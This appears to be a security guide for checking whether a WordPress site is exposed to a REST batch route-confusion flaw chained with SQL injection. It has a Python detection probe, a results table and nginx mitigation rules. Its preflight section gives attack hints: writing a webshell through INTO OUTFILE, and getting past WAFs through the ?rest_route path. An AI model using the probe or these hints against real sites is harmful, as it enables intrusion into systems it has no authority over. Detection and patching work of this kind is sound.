# WordPress REST Batch Route-Confusion RCE Verification

One-day probe for CVE-2026-63030 (REST batch route confusion) chained with CVE-2026-60137 (`WP_Query author__not_in` SQL injection), known as wp2shell.

## Affected and patched versions

- Affected: WordPress 6.9.0–6.9.4, 7.0.0–7.0.1
- Patched: WordPress 6.9.5, 7.0.2, 7.1-beta2, 6.8.6 (SQLi only)

## What the safe probe proves

The probe below confirms the **route confusion** and the **SQL injection** without writing to the database. It does **not** prove the full RCE bridge, which depends on extra environmental conditions.

## Non-destructive detection command

```bash
python3 - <<'EOF'
import urllib.request, json, ssl
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

payload = json.dumps({"requests": [
    {"method": "POST", "path": "///"},
    {"method": "POST", "path": "/wp/v2/posts"},
    {"method": "POST", "path": "/wp/v2/block-renderer/core/archives"},
    {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}
]}).encode()

req = urllib.request.Request(
    "https://www.example.com/wp-json/batch/v1",
    data=payload,
    headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
    method="POST"
)

try:
    r = urllib.request.urlopen(req, timeout=30, context=ctx)
    body = r.read().decode()
    print("STATUS:", r.status)
    if r.status == 207 and "parse_path_failed" in body and "block_cannot_read" in body and "rest_batch_not_allowed" in body:
        print("[VULNERABLE] CVE-2026-63030 route confusion active")
    else:
        print("[NOT VULNERABLE or BLOCKED] signature does not match")
    print(body[:1500])
except urllib.error.HTTPError as e:
    print("HTTP ERROR:", e.code, e.read().decode()[:500])
except Exception as e:
    print("ERROR:", type(e).__name__, e)
EOF
```

## Interpreting the result

| Result | Meaning |
|--------|---------|
| HTTP 207 + `parse_path_failed` + `block_cannot_read` + `rest_batch_not_allowed` | Route confusion is active; the site is vulnerable to the batch chain. |
| HTTP 207 without `block_cannot_read` | Endpoint alive but route-confusion signature missing — likely patched or WAF-normalized. |
| HTTP 403/401/406/timeout | WAF or edge is blocking the batch endpoint. This is a mitigation, not proof of patching. |
| HTTP 404 | REST API disabled, or the path has been removed. |
| Network unreachable | Your IP was blocked, the site is down, or routing is broken. Re-test from another vantage point before concluding anything. |

## Full chain preflight checks

Before running an RCE PoC, check whether the later-stage primitives are likely to work:

1. **Persistent object cache**: If Redis/Memcached is in use, UNION-based fake-`WP_Post` primitives often fail because `WP_Query` enters split mode and hydrates from cache. The blind/timing SQLi channel still works, but the admin-creation bridge may not.
2. **MySQL `FILE` privilege**: If `SELECT ... INTO OUTFILE` is available, the object-cache limitation can be bypassed by writing a webshell directly.
3. **WAF on `/wp-json/batch/v1`**: Some WAFs block only the pretty-permalink form. Always test `?rest_route=/batch/v1` as well.

## Immediate mitigations

Block the vulnerable endpoint at nginx:

```nginx
location ~ ^/wp-json/batch/v1$ {
    return 403;
}

location ~* /index\.php$ {
    if ($arg_rest_route = "/batch/v1") {
        return 403;
    }
}
```

Then reload:

```bash
nginx -t && systemctl reload nginx
```

The durable fix is to upgrade WordPress to 6.9.5 / 7.0.2 or later.

## Distinguishing exploited from blocked

A target that becomes unreachable during testing is not the same as a patched target. Always distinguish:

- Vulnerability still present but probe blocked by WAF/IP
- Vulnerability present and reachable
- Endpoint removed (404)
- Site genuinely unreachable from the current network

Report only what the most recent reachable probe can prove.
